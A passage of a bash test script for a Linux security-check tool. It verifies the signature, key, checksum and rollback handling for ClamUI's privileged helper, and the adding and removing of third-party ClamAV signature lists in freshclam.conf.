    rm -rf "$STATE_DIR/clamui-helper"; hsign; hrun
    [[ -f "$STATE_DIR/clamui-helper/$HR" && "$(stat -c %a "$STATE_DIR/clamui-helper")" == 700 && "$(stat -c %a "$STATE_DIR/clamui-helper/$HR")" == 600 ]] \
        && cmp -s "$STATE_DIR/clamui-helper/$HR" "$REL/$HR" && [[ "$(stat -c %a "$STATE_DIR/clamui-helper/$HR.sha256")" == 600 \
        && "$(cat "$STATE_DIR/clamui-helper/$HR.sha256")" == "$(sha256sum < "$REL/$HR" | cut -d' ' -f1)" ]] && echo "helper-copy-kept"
    OLDH=clamui-privileged-helper-0.6.1-1.x86_64; printf 'old rpm\n' > "$STATE_DIR/clamui-helper/$OLDH.rpm"
    sha256sum < "$STATE_DIR/clamui-helper/$OLDH.rpm" | cut -d' ' -f1 > "$STATE_DIR/clamui-helper/$OLDH.rpm.sha256"
    # An older copy still there: only the new one, OLD's (the undo's) and
    # one an earlier update's undo not run yet names stay; one named only
    # by an undo already run goes.
    OLDER=clamui-privileged-helper-0.5.0-1.x86_64.rpm; printf 'older\n' > "$STATE_DIR/clamui-helper/$OLDER"; printf 'x\n' > "$STATE_DIR/clamui-helper/$OLDER.sha256"
    PEND=clamui-privileged-helper-0.4.0-1.x86_64.rpm; printf 'pending\n' > "$STATE_DIR/clamui-helper/$PEND"; printf 'x\n' > "$STATE_DIR/clamui-helper/$PEND.sha256"
    mkdir -p "$STATE_DIR/undo/r1"
    printf 'kept=%s\n' "$STATE_DIR/clamui-helper/$PEND" > "$STATE_DIR/undo/r1/01-undo.sh"
    printf 'kept=%s\n' "$STATE_DIR/clamui-helper/$OLDER" > "$STATE_DIR/undo/r1/02-undo.done"
    # A name that only appears inside another one in an undo step not run
    # yet does not keep a copy: only the exact "kept=" line does.
    SIM=clamui-privileged-helper-0.5.1-1.x86_64.rpm; printf 'sim\n' > "$STATE_DIR/clamui-helper/$SIM"
    printf '# kept=%s\nkept=%s.old\n' "$STATE_DIR/clamui-helper/$SIM" "$STATE_DIR/clamui-helper/$SIM" > "$STATE_DIR/undo/r1/03-undo.sh"
    hrun "$OLDH"
    [[ ! -e "$STATE_DIR/clamui-helper/$SIM" && -f "$STATE_DIR/clamui-helper/$PEND" ]] && echo "helper-copy-name-matched-exactly"
    [[ ! -e "$STATE_DIR/clamui-helper/$OLDER" && ! -e "$STATE_DIR/clamui-helper/$OLDER.sha256" && -f "$STATE_DIR/clamui-helper/$HR" \
       && -f "$STATE_DIR/clamui-helper/$HR.sha256" && -f "$STATE_DIR/clamui-helper/$OLDH.rpm" && -f "$STATE_DIR/clamui-helper/$OLDH.rpm.sha256" \
       && -f "$STATE_DIR/clamui-helper/$PEND" && -f "$STATE_DIR/clamui-helper/$PEND.sha256" ]] \
        && echo "helper-older-copies-deleted"
    rm -rf "$STATE_DIR/undo/r1" "$STATE_DIR/clamui-helper/$PEND" "$STATE_DIR/clamui-helper/$PEND.sha256"
    : > "$W/helper.log"
    RPM_SAYS="$OLDH" RO_STATUS='{"deployments":[{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo"
    [[ "$(grep '^rpm-ostree' "$W/helper.log")" == "rpm-ostree install --uninstall=clamui-privileged-helper-0.6.2-3.x86_64 $STATE_DIR/clamui-helper/$OLDH.rpm" \
       && "$(cat "$W/clam-fix.say")" == *"puts $OLDH back, from the copy of its file kept"* ]] && echo "helper-undo-puts-the-old-back"
    # A copy that is not that package any more: only taken out, and said.
    : > "$W/helper.log"
    o=$(RPM_SAYS="something-else" RO_STATUS='{"deployments":[{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo")
    [[ "$(grep '^rpm-ostree' "$W/helper.log")" == "rpm-ostree uninstall clamui-privileged-helper-0.6.2-3.x86_64" && "$o" == *"it is not put back"* ]] && echo "helper-undo-changed-copy-not-used"
    # A copy changed since it was kept (another checksum), even one that
    # still says it is that package: not layered again, only taken out.
    printf 'old rpm, changed\n' > "$STATE_DIR/clamui-helper/$OLDH.rpm"; : > "$W/helper.log"
    o=$(RPM_SAYS="$OLDH" RO_STATUS='{"deployments":[{"booted":true,"requested-local-packages":["clamui-privileged-helper-0.6.2-3.x86_64"]}]}' PATH="$W/helper-bin:$PATH" bash "$W/clam-fix.undo")
    [[ "$(grep '^rpm-ostree' "$W/helper.log")" == "rpm-ostree uninstall clamui-privileged-helper-0.6.2-3.x86_64" && "$o" == *"changed since it was kept"*"it is not put back"* ]] \
        && echo "helper-undo-checks-the-copy-checksum"
    rm -f "$STATE_DIR/clamui-helper/$OLDH.rpm"; hrun "$OLDH"
    grep -qx "kept=''" "$W/clam-fix.undo" && grep -q "the older one is not put back (no copy of its file was kept)" "$W/clam-fix.say" && echo "helper-undo-without-copy-said"
    # A copy that cannot be kept (its folder's place is taken by a file):
    # the fix stops before rpm-ostree, so nothing is layered.
    rm -rf "$STATE_DIR/clamui-helper"; : > "$STATE_DIR/clamui-helper"; hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && [[ -z "$(ls -A "$W/fixtmp")" ]] \
        && grep -q "Could not keep a copy of $HR, so undoing a later update could not put this version back. Nothing was installed." "$W/helper.out" \
        && grep -q 'Nothing was installed."; exit 1; fi$' "$W/clam-fix.sh" && echo "helper-no-copy-nothing-layered"
    rm -f "$STATE_DIR/clamui-helper"
    apply_change() { printf '%s\n' "$1" > "$W/clam-fix.sh"; printf '%s\n' "$2" > "$W/clam-fix.undo"; return 0; }
    # Refused, nothing layered: a key that is not the pinned one ...
    _CLAMUI_KEY_FPR=037273A518BE90BA6EA27B3CDEF2A3E473DE1E26; hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "is not the expected one" "$W/helper.out" && [[ -z "$(ls -A "$W/fixtmp")" ]] && echo "helper-wrong-key-refused"
    [[ -z "$(grep '^curl' "$W/helper.log")" ]] && grep -q "is not the expected one" "$W/helper.out" && echo "helper-wrong-key-refused-before-download"
    # ... ClamUI's real key (shipped, with the pinned fingerprint) against a signature by another key ...
    _CLAMUI_KEY="$HERE/../lib/keys/clamui-signing-key.asc"; hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "signature of $HR is not good" "$W/helper.out" && echo "helper-other-signer-refused"
    [[ "$(gpg --batch --show-keys --with-colons "$_CLAMUI_KEY" 2>/dev/null | awk -F: '$1 == "pub" { p = 1; next } p && $1 == "fpr" { print $10; p = 0 }')" == 037273A518BE90BA6EA27B3CDEF2A3E473DE1E26 ]] && echo "shipped-key-is-the-pinned-one"
    _CLAMUI_KEY="$W/test-key.asc"; _CLAMUI_KEY_FPR="$TFPR"
    # ... a file changed after signing (with a matching checksum) ...
    hsign; printf 'x' >> "$REL/$HR"; (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS); hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "is not good" "$W/helper.out" && echo "helper-changed-file-refused"
    # ... a checksum that does not match ...
    hsign; sed -i "1s/^[0-9a-f]*/$(printf '0%.0s' {1..64})/" "$REL/SHA256SUMS"; hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "does not match its checksum" "$W/helper.out" && echo "helper-checksum-refused"
    # ... another package, and a download that fails.
    hsign; RPM_SAYS="something-else 0.6.2" hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "is not ClamUI's helper 0.6.2" "$W/helper.out" && echo "helper-other-package-refused"
    # ... a release with no single helper file for this machine ...
    relj "$HR" clamui-privileged-helper-0.6.2-4.x86_64.rpm SHA256SUMS; hrun; rc=$?
    r1=$rc; o1=$(cat "$W/helper.out"); relj "clamui-privileged-helper-0.6.2-1.x86_64.rpm.bak" "x$HR" SHA256SUMS; hrun; rc=$?
    [[ $r1 -ne 0 && $rc -ne 0 && "$o1" == *"no single helper file"* ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && echo "helper-asset-name-strict"
    relj "$HR" "$HR.asc" SHA256SUMS
    # The manual steps, run as printed (with the real gpg and the test key;
    # curl and rpm are stubs, the install line only says what it would
    # install): as strict as the fix. HTTPS only; installed only with a good
    # signature by the pinned key, its checksum and the right package; a
    # wrong key, a bad signature, a checksum that does not match, another
    # package, or not exactly one helper file in the release: stopped. The
    # key is the one that comes with Security Check (here the test key);
    # only when that file is not there is it downloaded, and checked the
    # same way.
    (
        IS_OSTREE=0; mkdir -p "$W/manual-bin" "$W/manual-tmp"
        printf '#!/bin/bash\necho "curl $*" >> "%s"\nout=""; u=""\nwhile [ $# -gt 0 ]; do case "$1" in -o) out=$2; shift ;; *) u=$1 ;; esac; shift; done\nif [ -n "$out" ]; then cp -- "%s/${u##*/}" "$out"; else cat -- "%s/${u##*/}"; fi\n' \
            "$W/manual.log" "$REL" "$REL" > "$W/manual-bin/curl"
        chmod 755 "$W/manual-bin/curl"
        M=$(_clamui_helper_manual 0.6.2 x86_64); M="${M//sudo dnf install/echo installed}"
        cp "$HERE/../lib/keys/clamui-signing-key.asc" "$W/real-key.asc"
        M2=$(_CLAMUI_KEY="$W/real-key.asc" _clamui_helper_manual 0.6.2 x86_64); M2="${M2//sudo dnf install/echo installed}"
        M3=$(_CLAMUI_KEY="$W/no-such-key.asc" _clamui_helper_manual 0.6.2 x86_64); M3="${M3//sudo dnf install/echo installed}"
        mrun() { : > "$W/manual.log"; (cd "$W/manual-tmp" && TMPDIR="$W/manual-tmp" PATH="$W/manual-bin:$W/helper-bin:$PATH" bash -c "${1:-$M}" 2>&1); }
        relj "$HR" "$HR.asc" clamui-privileged-helper-0.6.2-3.aarch64.rpm SHA256SUMS "x$HR.bak"
        hsign; cp "$HERE/../lib/keys/clamui-signing-key.asc" "$REL/signing-key.asc"; o1=$(mrun)
        n_http=$(grep -c . "$W/manual.log"); n_https=$(grep -c -- "--proto =https --proto-redir =https" "$W/manual.log")
        o2=$(mrun "$M2")
        cp "$W/test-key.asc" "$REL/signing-key.asc"; o8=$(mrun "$M3")
        n_dl=$(grep -c -- "--proto =https --proto-redir =https -o key.asc " "$W/manual.log")
        cp "$HERE/../lib/keys/clamui-signing-key.asc" "$REL/signing-key.asc"; o9=$(mrun "$M3")
        cp "$W/test-key.asc" "$REL/signing-key.asc"; printf 'x' >> "$REL/$HR"; (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS); o3=$(mrun)
        hsign; sed -i "1s/^[0-9a-f]*/$(printf '0%.0s' {1..64})/" "$REL/SHA256SUMS"; o4=$(mrun)
        hsign; o5=$(RPM_SAYS="something-else 0.6.2" mrun)
        relj "$HR" clamui-privileged-helper-0.6.2-4.x86_64.rpm SHA256SUMS; o6=$(mrun)
        relj "x$HR" SHA256SUMS; o7=$(mrun)
        relj "$HR" "$HR.asc" SHA256SUMS
        [[ "$M" != *sudo* && "$o1" == "installed ./$HR" && $n_http -eq 4 && $n_https -eq 4 \
           && "$o2" == "key.asc is not ClamUI's signing key ($TFPR): stop here." \
           && "$o8" == "installed ./$HR" && $n_dl -eq 1 && "$o9" == "$o2" \
           && "$o3" == "The signature of $HR is not good: stop here." \
           && "$o4" == "$HR does not match its checksum in SHA256SUMS: stop here." \
           && "$o5" == "$HR is not ClamUI's helper 0.6.2: stop here." \
           && "$o6" == "ClamUI's release 0.6.2 has no single helper file for x86_64: stop here." && "$o7" == "$o6" ]] \
            && echo "helper-manual-as-strict-as-the-fix" || printf 'manual steps gave:\n%s\n' "$o1" "$o2" "$o3" "$o4" "$o5" "$o6" "$o7" "$o8" "$o9"
    )
    # ... a signature or key that has expired, and (accepted) a signing subkey of the pinned key.
    GH2="$W/gpg-old"; rm -rf "$GH2"; mkdir -m 700 "$GH2"
    og() { gpg --batch --homedir "$GH2" --pinentry-mode loopback --passphrase '' "$@" > /dev/null 2>&1; }
    og --faked-system-time 20200101T000000! --quick-gen-key 'Old Signer <o@example.invalid>' ed25519 sign 1y
    OFPR=$(gpg --batch --homedir "$GH2" --with-colons --list-keys 2>/dev/null | awk -F: '$1 == "fpr" { print $10; exit }')
    gpg --batch --homedir "$GH2" --armor --export "$OFPR" > "$W/old-key.asc" 2>/dev/null
    _CLAMUI_KEY="$W/old-key.asc"; _CLAMUI_KEY_FPR="$OFPR"
    rm -f "$REL/$HR.asc"; og --faked-system-time 20200201T000000! --armor --detach-sign -o "$REL/$HR.asc" "$REL/$HR"; (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS)
    hrun; rc=$?; st=$(gpg --batch --homedir "$GH2" --status-fd 1 --verify "$REL/$HR.asc" "$REL/$HR" 2>/dev/null)
    [[ -n "$OFPR" && $rc -ne 0 && "$st" == *" VALIDSIG "* && "$st" == *" EXPKEYSIG "* ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "is not good" "$W/helper.out" && echo "helper-expired-key-refused"
    grep -q "has expired" "$W/helper.out" && [[ -z "$(grep '^curl' "$W/helper.log")" ]] && echo "helper-expired-key-said-before-download"
    kp1=$(_clamui_key_problem); _CLAMUI_KEY_FPR=037273A518BE90BA6EA27B3CDEF2A3E473DE1E26; kp2=$(_clamui_key_problem)
    _CLAMUI_KEY="$HERE/../lib/keys/clamui-signing-key.asc"; kp3=$(_clamui_key_problem)
    _CLAMUI_KEY="$W/old-key.asc"; _CLAMUI_KEY_FPR="$OFPR"
    [[ "$kp1" == *"has expired"* && "$kp2" == *"is not the expected one"* && -z "$kp3" ]] && echo "helper-key-problem-told-at-check-time"
    rm -rf "$GH2"; mkdir -m 700 "$GH2"
    og --faked-system-time 20200101T000000! --quick-gen-key 'Old Signer <o@example.invalid>' ed25519 sign never
    OFPR=$(gpg --batch --homedir "$GH2" --with-colons --list-keys 2>/dev/null | awk -F: '$1 == "fpr" { print $10; exit }')
    gpg --batch --homedir "$GH2" --armor --export "$OFPR" > "$W/old-key.asc" 2>/dev/null; _CLAMUI_KEY_FPR="$OFPR"
    rm -f "$REL/$HR.asc"; og --faked-system-time 20200201T000000! --default-sig-expire 1d --armor --detach-sign -o "$REL/$HR.asc" "$REL/$HR"; (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS)
    hrun; rc=$?; st=$(gpg --batch --homedir "$GH2" --status-fd 1 --verify "$REL/$HR.asc" "$REL/$HR" 2>/dev/null)
    [[ -n "$OFPR" && $rc -ne 0 && "$st" == *" VALIDSIG "* && "$st" == *" EXPSIG "* ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "is not good" "$W/helper.out" && echo "helper-expired-signature-refused"
    # A key with a separate signing subkey: VALIDSIG names the subkey first, the pinned primary key last.
    GH3="$W/gpg-sub"; rm -rf "$GH3"; mkdir -m 700 "$GH3"
    sg() { gpg --batch --homedir "$GH3" --pinentry-mode loopback --passphrase '' "$@" > /dev/null 2>&1; }
    sg --quick-gen-key 'Sub Signer <s@example.invalid>' ed25519 cert never
    SFPR=$(gpg --batch --homedir "$GH3" --with-colons --list-keys 2>/dev/null | awk -F: '$1 == "fpr" { print $10; exit }')
    sg --quick-add-key "$SFPR" ed25519 sign never
    gpg --batch --homedir "$GH3" --armor --export "$SFPR" > "$W/sub-key.asc" 2>/dev/null
    _CLAMUI_KEY="$W/sub-key.asc"; _CLAMUI_KEY_FPR="$SFPR"
    rm -f "$REL/$HR.asc"; sg --armor --detach-sign -o "$REL/$HR.asc" "$REL/$HR"; (cd "$REL" && sha256sum "$HR" "$HR.asc" > SHA256SUMS)
    hrun; rc=$?
    [[ -n "$SFPR" && $rc -eq 0 && "$(grep -c '^rpm-ostree install' "$W/helper.log")" -eq 1 ]] && echo "helper-subkey-signature-accepted"
    _CLAMUI_KEY="$W/test-key.asc"; _CLAMUI_KEY_FPR="$TFPR"; hsign
    rm -f "$REL/$HR.asc"; hrun; rc=$?
    [[ $rc -ne 0 ]] && ! grep -q '^rpm-ostree' "$W/helper.log" && grep -q "Could not download" "$W/helper.out" && [[ -z "$(ls -A "$W/fixtmp")" ]] && echo "helper-failed-download-refused"

    # Extra signatures: off by default; on, the sources not listed already are offered in one block.
    rm -f "$CR/etc/clamd.d/scan.conf"; HAVE="clamscan freshclam"; FLATPAKS=""
    OWN="https://mirror.seichter.de/sanesecurity/phish.ndb"
    printf 'DatabaseMirror database.clamav.net\nDatabaseCustomURL %s\n' "$OWN" > "$CR/etc/freshclam.conf"; cp "$CR/etc/freshclam.conf" "$W/extra.orig"
    for u in "${_CLAMAV_EXTRA_URLS[@]}"; do echo x > "$CR/var/lib/clamav/$(_clamav_custom_file "$u")"; done
    CLAMAV_EXTRA_SIGS=0; case_
    [[ "$(fi_ "Extra virus signatures are")" -eq 99 ]] && echo "extra-sigs-off-by-default"
    CLAMAV_EXTRA_SIGS=1; case_
    add=(); for u in "${_CLAMAV_EXTRA_URLS[@]}"; do [[ "$u" == "$OWN" ]] || add+=("$u"); done
    i=$(fi_ "Extra virus signatures are turned on")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamav_extra_on ${add[*]}" && ${#add[@]} -eq 6 && "${F_SEV[i]}" == info && "${F_DETAIL[i]}" == *"without a formal licence"* ]] && echo "extra-sigs-on-offered"
    XF="$RW/extra-fc.conf"; cp "$W/extra.orig" "$XF"
    fix_clamav_extra_on "${add[@]}"
    sed -i "s|/etc/freshclam.conf|$XF|g" "$W/clam-fix.sh" "$W/clam-fix.undo"; cp "$W/clam-fix.sh" "$W/extra-on.sh"; cp "$W/clam-fix.undo" "$W/extra-on.undo"
    cfix "$W/extra-on.sh"; rc=$?
    [[ $rc -eq 0 && "$(sed -n 3p "$XF")" == "$_CLAMAV_EXTRA_BEGIN" && "$(sed -n 4p "$XF")" == "DatabaseCustomURL https://mirror.seichter.de/sanesecurity/rogue.hdb" \
       && "$(tail -n 2 "$XF" | head -n 1)" == "DatabaseCustomURL https://sigs.interserver.net/interserver256.hdb" && "$(tail -n 1 "$XF")" == "$_CLAMAV_EXTRA_END" \
       && "$(grep -c "^DatabaseCustomURL $OWN$" "$XF")" -eq 1 && "$(wc -l < "$XF")" -eq 10 && "$(grep -c sigwhitelist "$XF")" -eq 0 && "$(cat "$W/clam-fix.log")" == "systemctl try-restart clamav-freshclam.service" ]] && echo "extra-sigs-block-added"
    cp "$XF" "$W/extra.on"; cfix "$W/extra-on.sh"; rc=$?
    [[ $rc -eq 3 ]] && cmp -s "$XF" "$W/extra.on" && echo "extra-sigs-added-once"
    # Set up and on: a note; freshclam's check of extra sources still works with the block.
    cp "$XF" "$CR/etc/freshclam.conf"; case_
    [[ "$(fi_ "Extra virus signatures are")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"Extra virus signatures (third-party, turned on in Settings): 6 list(s)"* ]] && echo "extra-sigs-on-and-set-up"
    # The block changed (by hand, or an older version): said; the fix writes only the block again.
    { cat "$W/extra.orig"; printf '%s\n' "$_CLAMAV_EXTRA_BEGIN" "DatabaseCustomURL https://old.example/sanesecurity/x.ndb"
      for u in "${add[@]:1}"; do printf 'DatabaseCustomURL %s\n' "$u"; done
      printf '%s\nDatabaseMirror after.example\n' "$_CLAMAV_EXTRA_END"; } > "$CR/etc/freshclam.conf"; cp "$CR/etc/freshclam.conf" "$W/extra.drift"; case_
    i=$(fi_ "The extra virus signatures in /etc/freshclam.conf differ")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamav_extra_rewrite /var/lib/clamav ${add[*]}" && "${F_DETAIL[i]}" == *"Missing from it:"*"${add[0]}"* \
       && "${F_DETAIL[i]}" == *"https://old.example/sanesecurity/x.ndb"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "extra-sigs-drift-found"
    XR="$RW/extra-rw.conf"; cp "$W/extra.drift" "$XR"
    CHANGE_WARN=(); fix_clamav_extra_rewrite /var/lib/clamav "${add[@]}"; w0="${CHANGE_WARN[*]}"
    sed -i "s|/etc/freshclam.conf|$XR|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    cfix "$W/clam-fix.sh"; rc=$?
    { cat "$W/extra.orig"; _clamav_extra_lines "${add[@]}"; echo "DatabaseMirror after.example"; } > "$W/extra.want"
    [[ $rc -eq 0 ]] && cmp -s "$XR" "$W/extra.want" && ! compgen -G "$RW/extra-rw.conf.*" > /dev/null && echo "extra-sigs-drift-block-rewritten"
    cfix "$W/clam-fix.undo"; cmp -s "$XR" "$W/extra.drift" && echo "extra-sigs-drift-undo"
    # A block an earlier version wrote, with Sanesecurity's ignore list
    # (it can switch detections off): it differs; the fix takes the list out
    # of the block and deletes its file (clamd reloads); undo puts it back.
    IGN="https://mirror.seichter.de/sanesecurity/sigwhitelist.ign2"
    { cat "$W/extra.orig"; _clamav_extra_lines "$IGN" "${add[@]}"; } > "$CR/etc/freshclam.conf"; cp "$CR/etc/freshclam.conf" "$W/extra.ign"; case_
    i=$(fi_ "The extra virus signatures in /etc/freshclam.conf differ")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamav_extra_rewrite /var/lib/clamav ${add[*]}" && "${F_DETAIL[i]}" == *"no longer adds sigwhitelist.ign2"* \
       && "${F_MANUAL[i]}" == *"sudo rm -f -- /var/lib/clamav/sigwhitelist.ign2"* && -z "$(bash -n <<< "${F_MANUAL[i]}" 2>&1)" ]] && echo "extra-sigs-ignore-list-is-drift"
    XI="$RW/extra-ign.conf"; cp "$W/extra.ign" "$XI"; XIDB="$RW/extra-ign-db"; mkdir -p "$XIDB"
    for u in "$IGN" "${add[@]}"; do echo x > "$XIDB/$(_clamav_custom_file "$u")"; done
    # The undo lists it again but cannot bring its file back: said.
    CHANGE_WARN=(); fix_clamav_extra_rewrite "$XIDB" "${add[@]}"
    [[ -z "${w0:-}" && "${CHANGE_WARN[*]}" == *"undo leaves files out|Undo lists sigwhitelist.ign2 in freshclam.conf again but does not bring back the deleted file"*"until freshclam's next update"* ]] \
        && echo "extra-sigs-ignore-list-undo-said"
    sed -i "s|/etc/freshclam.conf|$XI|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    cfix "$W/clam-fix.sh"; rc=$?
    { cat "$W/extra.orig"; _clamav_extra_lines "${add[@]}"; } > "$W/extra.ign-want"
    [[ $rc -eq 0 && ! -e "$XIDB/sigwhitelist.ign2" && -e "$XIDB/rogue.hdb" && "$(find "$XIDB" -type f | wc -l)" -eq 6 ]] && cmp -s "$XI" "$W/extra.ign-want" \
        && grep -q 'reload-or-restart clamd@scan.service' "$W/clam-fix.log" && cfix "$W/clam-fix.undo" && cmp -s "$XI" "$W/extra.ign" \
        && echo "extra-sigs-ignore-list-taken-out"
    cp "$XF" "$CR/etc/freshclam.conf"
    FCLOG="WARNING: downloadFile: Unexpected response (410) from https://sigs.interserver.net/interserver256.hdb"; case_
    [[ "${F_FIX[0]:-}" == "fix_clamav_custom_off https://sigs.interserver.net/interserver256.hdb" ]] && echo "custom-check-reads-the-block"
    FCLOG=""
    # Off again: a fix takes the block out and deletes its files (not those of the user's own line).
    CLAMAV_EXTRA_SIGS=0; case_
    i=$(fi_ "Extra virus signatures are turned off")
    [[ $i -ne 99 && "${F_FIX[i]}" == "fix_clamav_extra_off /var/lib/clamav ${add[*]}" ]] && echo "extra-sigs-off-offered"
    XDB="$RW/extra-db"; mkdir -p "$XDB"; for u in "${_CLAMAV_EXTRA_URLS[@]}"; do echo x > "$XDB/$(_clamav_custom_file "$u")"; done; echo x > "$XDB/main.cvd"
    fix_clamav_extra_off "$XDB" "${add[@]}"
    sed -i "s|/etc/freshclam.conf|$XF|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(ls "$XDB" | tr '\n' ' ')" == "main.cvd phish.ndb " ]] && cmp -s "$XF" "$W/extra.orig" && echo "extra-sigs-block-taken-out"
    [[ "$(tr '\n' '|' < "$W/clam-fix.log")" == "systemctl try-restart clamav-freshclam.service|systemctl is-active --quiet clamd@scan.service|systemctl reload-or-restart clamd@scan.service|" ]] && echo "extra-sigs-off-reloads-clamd"
    # clamd not running: no reload.
    cp "$W/extra.on" "$XF"; cp "$W/clam-bin/systemctl" "$W/systemctl.keep"
    printf '#!/bin/bash\necho "systemctl $*" >> "%s"\n[ "$1" != is-active ]\n' "$W/clam-fix.log" > "$W/clam-bin/systemctl"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 0 && "$(grep -c reload "$W/clam-fix.log")" -eq 0 ]] && cmp -s "$XF" "$W/extra.orig" && echo "extra-sigs-off-no-reload-when-clamd-stopped"
    cp "$W/systemctl.keep" "$W/clam-bin/systemctl"
    cfix "$W/clam-fix.sh"; rc=$?
    [[ $rc -eq 3 ]] && cmp -s "$XF" "$W/extra.orig" && echo "extra-sigs-taken-out-once"
    cfix "$W/clam-fix.undo"
    cmp -s "$XF" "$W/extra.on" && echo "extra-sigs-off-undo"
    cfix "$W/extra-on.undo"
    cmp -s "$XF" "$W/extra.orig" && echo "extra-sigs-on-undo"
    # Files are deleted only where root alone can change the folder and
    # every folder above it, checked again when the fix runs: in a folder
    # of root's that others may write (sticky, as /tmp), or one below a
    # folder others may write, nothing is deleted, and that is said.
    SDB="$RW/sticky-db"; ODB="$RW/open-up/db"; rm -rf "$SDB" "$RW/open-up"; mkdir -p "$SDB" "$ODB"; chmod 1777 "$SDB"; chmod 777 "$RW/open-up"
    # The rest of the change is made and kept: the fix ends well (a failed
    # one would offer to roll back, turning the lists on again), and says
    # the files were not deleted, as its after-note too: it never reports
    # them deleted.
    okr=""; okf=""
    for d in "$SDB" "$ODB"; do
        for u in "${_CLAMAV_EXTRA_URLS[@]}"; do echo x > "$d/$(_clamav_custom_file "$u")"; done
        n0=$(find "$d" -type f | wc -l)
        cp "$W/extra.on" "$XF"; fix_clamav_extra_off "$d" "${add[@]}"
        sed -i "s|/etc/freshclam.conf|$XF|g" "$W/clam-fix.sh" "$W/clam-fix.undo"
        rm -f "$W/clam-fix.note"; _fix_note="$W/clam-fix.note" cfix "$W/clam-fix.sh"; rc=$?
        [[ $n0 -gt 1 && "$(find "$d" -type f | wc -l)" -eq $n0 ]] && cmp -s "$XF" "$W/extra.orig" \
            && grep -qF "not deleted: the lists' files in $d" "$W/clam-fix.out" && okr+="1"
        [[ $rc -eq 0 ]] && grep -qF "the files of the lists in $d were not deleted (another account can change that folder): delete them by hand" "$W/clam-fix.out" \
            && grep -qxF "The rest of the change was made, but the files of the lists in $d were not deleted (another account can change that folder): delete them by hand." "$W/clam-fix.note" \
            && grep -q 'systemctl try-restart clamav-freshclam.service' "$W/clam-fix.log" && okf+="1"
    done
    [[ "$okr" == 11 ]] && echo "extra-sigs-off-no-rm-in-open-folder"
    [[ "$okf" == 11 ]] && echo "extra-sigs-kept-files-said-fix-kept"
    cp "$W/extra.orig" "$XF"
    # A block without its end line is left alone.
    { cat "$W/extra.orig"; printf '%s\nDatabaseCustomURL https://x.example/a.ndb\n' "$_CLAMAV_EXTRA_BEGIN"; } > "$CR/etc/freshclam.conf"; case_
    [[ "$(fi_ "Extra virus signatures are")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"have lost their end line"* ]] && echo "extra-sigs-damaged-block-left-alone"
    # Lists that need the user's own key (URLhaus, SecuriteInfo): never added. Both not there: a finding only with the setting on.
    # MalwarePatrol takes no new home users: never suggested, only named (by host) when set up already.
    K="Extra virus signatures that need your own key"
    UHK="https://urlhaus-api.abuse.ch/v2/files/exports/UHSECRET42/urlhaus.ndb"
    SIK="https://www.securiteinfo.com/get/signatures/SISECRET42/securiteinfo.hdb"
    MPK="https://lists.malwarepatrol.net/cgi/getfile?receipt=MPSECRET42&product=41&list=clamav_basic"
    keyed_case() { printf 'DatabaseMirror database.clamav.net\n#DatabaseCustomURL https://www.securiteinfo.com/get/signatures/OLDSECRET42/x.hdb\n' > "$CR/etc/freshclam.conf"
                   for u in "$@"; do printf 'DatabaseCustomURL %s\n' "$u" >> "$CR/etc/freshclam.conf"; done
                   case_; check_deep_malware > "$W/keyed.out" 2>&1; }
    nosecret() { ! grep -q SECRET42 "$W/keyed.out" && [[ "${F_TITLE[*]}${F_DETAIL[*]}${F_MANUAL[*]}${F_FIX[*]}${F_NOW[*]}${F_AFTER[*]}${CHECK_NOTE[*]}${CHECK_SKIPPED[*]}" != *SECRET42* ]]; }
    defs 0; HAVE="clamscan freshclam"; FLATPAKS=""; SVC=enabled; SCAN_OUT="$(clam_sum 10)"; SCAN_RC=0; FCLOG=""
    # "Extra virus signatures" off in Settings: only a note that they can be added by hand.
    CLAMAV_EXTRA_SIGS=0; keyed_case
    [[ "$(fi_ "$K")" -eq 99 && "${CHECK_NOTE[check_deep_malware]:-}" == *"Extra virus signatures that need a free key of your own can be added by hand: URLhaus, SecuriteInfo (see \"Extra virus signatures\" in the README)"* ]] \
       && nosecret && echo "keyed-lists-setting-off-is-a-note"
    # On in Settings: both not there is an info finding without a fix.
    CLAMAV_EXTRA_SIGS=1; keyed_case; i=$(fi_ "$K")
    [[ $i -ne 99 && "${F_TITLE[i]}" == "$K are not set up" && "${F_SEV[i]}" == info && -z "${F_FIX[i]}" \
       && "${F_DETAIL[i]}" == *"- URLhaus (abuse.ch)"*"- SecuriteInfo"* && "${F_DETAIL[i]}" == *"never adds them, because the key is personal"* \
